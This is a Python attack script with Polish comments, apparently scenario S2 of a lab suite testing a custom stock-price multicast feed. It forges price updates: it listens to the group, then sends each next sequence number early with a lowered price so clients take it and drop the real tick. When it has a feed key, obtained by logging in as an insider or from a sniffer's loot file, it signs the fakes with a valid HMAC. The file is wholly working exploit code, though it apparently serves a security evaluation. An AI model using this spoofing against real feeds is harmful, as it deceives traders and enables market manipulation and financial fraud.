"""S2 - fałszowanie feedu multicast.

Napastnik dołącza do grupy, a po każdym prawdziwym ticku n od razu nadaje tick n+1 z ceną zaniżoną o --bias.
Fałszywy n+1 dociera ~0,25 s przed prawdziwym, więc klient go przyjmuje, a prawdziwy odrzuca jako duplikat.
Źródłowe IP nie ma znaczenia (klient go nie sprawdza; podrobienie IP przez gniazdo surowe i tak jest trywialne).

Tryby (--mode):
  outsider - brak klucza: zwykłe MSG_PRICE_UPDATE albo MSG_PRICE_AUTH z losowym znacznikiem
  insider  - złośliwy klient z prawdziwym kontem: loguje się i dostaje klucz feedu jak każdy klient
  sniffed  - klucz z podsłuchu (attack_loot.json od sniff.py) - działa, gdy klucz poszedł bez TLS
"""
import argparse
import csv
import hashlib
import hmac
import os
import socket
import struct
import time

from common import (FEED_PORT, MCAST_GRP, RUN_DIR, Attack, load_loot, protocol, read_messages, security,
                    tcp_login)


class Forger(Attack):
    def __init__(self, mode, bias, login, password):
        super().__init__(f"feed_forge_{mode}")
        self.mode, self.bias = mode, bias
        self.login, self.password = login, password
        self.key = None            # (tryb, epoka, klucz) albo None
        self.forged = []           # (seq, cena) do porównania z tym, co przyjęli klienci
        self.stats.update(mode=mode, bias=bias, genuine_seen=0, forged_sent=0, key_obtained=0)

    def obtain_key(self):
        if self.mode == "insider":
            if getattr(self, "_sock", None) is not None:
                return             # jedno logowanie; bez STONX_FEED_AUTH serwer klucza nie wysyła
            self._sock = False
            try:
                sock = tcp_login(self.login, self.password)
                for m_type, payload in read_messages(sock, until_type=protocol.MSG_FEED_KEY):
                    if m_type == protocol.MSG_FEED_KEY:
                        self.key = protocol.unpack_feed_key(payload)
                self._sock = sock      # połączenie zostaje otwarte jak u zwykłego klienta
            except Exception as e:
                self.event("login_error", repr(e))
        elif self.mode == "sniffed":
            k = load_loot().get("feed_key")
            if k:
                self.key = (k["mode"], k["epoch"], bytes.fromhex(k["key"]))
        if self.key:
            self.stats["key_obtained"] = 1
            self.event("key", f"{self.key[0]};epoch={self.key[1]}")

    def forge(self, seq, ticker, price, ts, epoch):
        if security.FEED_AUTH == "none":
            return protocol.pack_price_update(seq, ticker, price, ts)
        body = struct.pack("!H", epoch) + protocol.ST_PRICE_UPDATE.pack(seq, ticker.encode(), price, ts)
        signed = bytes([protocol.MSG_PRICE_AUTH]) + body
        if self.key and self.key[0] == "hmac":
            tag = hmac.new(self.key[2], signed, hashlib.sha256).digest()[:security.HMAC_LEN]
        else:   # bez klucza (albo z publicznym kluczem Ed25519) napastnik może tylko zgadywać
            tag = os.urandom(security.HMAC_LEN if security.FEED_AUTH == "hmac" else 64)
        return protocol._pack_message(protocol.MSG_PRICE_AUTH, body + tag)

    def run(self):
        rx = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        rx.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        rx.bind(("", FEED_PORT))
        rx.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP,
                      struct.pack("4sL", socket.inet_aton(MCAST_GRP), socket.INADDR_ANY))
        rx.settimeout(0.5)
        tx = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        tx.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 1)
        tx.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_LOOP, 0)   # nie reagujemy na własne pakiety

        last_seq = 0
        mine = set()
        while self.running:
            if self.mode != "outsider" and self.key is None:
                self.obtain_key()      # sniffed: czekamy, aż podsłuch zdobędzie klucz
            try:
                data, _ = rx.recvfrom(2048)
            except socket.timeout:
                continue
            if len(data) < 5:
                continue
            m_type, m_len = protocol.unpack_header(data[:5])
            payload = data[5:5 + m_len]
            epoch = 0
            if m_type == protocol.MSG_PRICE_UPDATE:
                seq, ticker, price, ts = protocol.unpack_price_update(payload)
            elif m_type == protocol.MSG_PRICE_AUTH:
                epoch = struct.unpack_from("!H", payload)[0]
                seq, ticker, price, ts = protocol.unpack_price_update(payload[2:2 + protocol.ST_PRICE_UPDATE.size])
            else:
                continue
            if (seq, round(price, 6)) in mine:   # własny pakiet (Windows ignoruje IP_MULTICAST_LOOP=0 nadawcy)
                continue
            if seq <= last_seq:        # duplikat (własnych pakietów nie widzimy: IP_MULTICAST_LOOP=0)
                continue
            last_seq = seq
            self.inc("genuine_seen")
            fake = round(price * (1 - self.bias), 6)
            tx.sendto(self.forge(seq + 1, ticker.decode(), fake, ts + 0.25, epoch), (MCAST_GRP, FEED_PORT))
            self.forged.append((seq + 1, fake))
            mine.add((seq + 1, fake))
            self.inc("forged_sent")

        with open(RUN_DIR / "attack_forged.csv", "w", newline="", encoding="utf-8") as f:
            w = csv.writer(f, delimiter=";")
            w.writerow(["seq", "price"])
            w.writerows(self.forged)
        self.save()


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["outsider", "insider", "sniffed"], default="outsider")
    ap.add_argument("--bias", type=float, default=0.2, help="o ile zaniżyć cenę (0.2 = -20%%)")
    ap.add_argument("--login", default="kacper")
    ap.add_argument("--password", default="kacper")
    a = ap.parse_args()
    Forger(a.mode, a.bias, a.login, a.password).run()
